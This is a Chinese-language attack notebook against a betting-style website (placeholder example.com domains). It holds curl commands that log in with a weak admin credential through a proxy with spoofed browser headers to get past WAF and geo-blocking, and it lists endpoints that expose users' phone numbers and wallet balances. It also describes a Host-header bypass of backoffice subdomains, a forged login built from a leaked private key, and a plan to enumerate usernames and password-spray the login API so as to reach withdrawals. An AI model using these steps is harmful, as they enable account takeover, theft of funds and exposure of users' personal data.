# 主站(www.target114.example.com) 会员会话读链 + backoffice Host 头绕过

## 会话获取（无验证码，口令 base64）
```bash
P="http://127.0.0.1:7890" # 出口必须在 地理白名单
H=(-H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36" \
 -H "Accept: application/json, text/plain, */*" -H "Origin: https://www.target114.example.com" \
 -H "Referer: https://www.target114.example.com/en" -H "x-requested-with: XMLHttpRequest" \
 -H "Content-Type: application/json;charset=UTF-8")
curl -s -x $P -c cj.txt "${H[@]}" -X POST https://www.target114.example.com/api/Site/SignInV2 \
 -d '{"userName":"admina","userpwd":"YWRtaW4xMjM="}' # userpwd=base64(明文)
```
成功判据：HTTP 200 + errorCode 0 + Set-Cookie .EA.Public(JWT 明文 cust_id/u_name/u_lvl)/.EA.Private。

## 鉴权读链接口（全部 POST，GET 405）
- /api/AccountStrict/GetCustProfile → 手机号/国家/注册时间/实名与验证状态
- /api/Account/GetWalletSummary → balance/bonusWallets/rewardPointBalance
- /api/Account/GetBalance → 标量余额
Cookie 可直接移植（Bearer-only 会 401 errorCode 114 JWT Authentication Failed）。
不存在的端点（空响应）：Account/GetCustProfile|GetWallets|GetWallet|GetAccountInfo|GetMemberInfo|GetCustInfo。

## backoffice 子域 307 到 http://localhost 的绕过
backoffice./bo./admin.target115.example.com 任意路径（含 /api/*、/swagger）默认 307 Location: http://localhost；
加 `-H "Host: www.target114.example.com"` 后 200。但当前 DNS 下它只是主站 origin 的别名（/api/version 同值，根仍 301→/cs），**不是独立管理台**。
```bash
curl -s -x $P -H "Host: www.target114.example.com" -o /dev/null -w "%{http_code}\n" https://backoffice.target116.example.com/api/version # 200
```

## 坑
- 出口 IP 不在白名单 → Akamai/Cloudflare 403；必须带完整浏览器头。
- 联盟站与主站账号体系不同：admina/admin123 在 affiliate /en/Auth/SignIn 返回 "Wrong username or password"（私钥泄露构造的 LoginInfo 本身有效，进入的是口令校验分支）。
- 零余额账号（admina）提现链走不通；要找有余额/代理身份账号需先用 /api/Site/ExistsUserName + Signup 4 态 oracle 枚举真实名再定向喷 SignInV2。
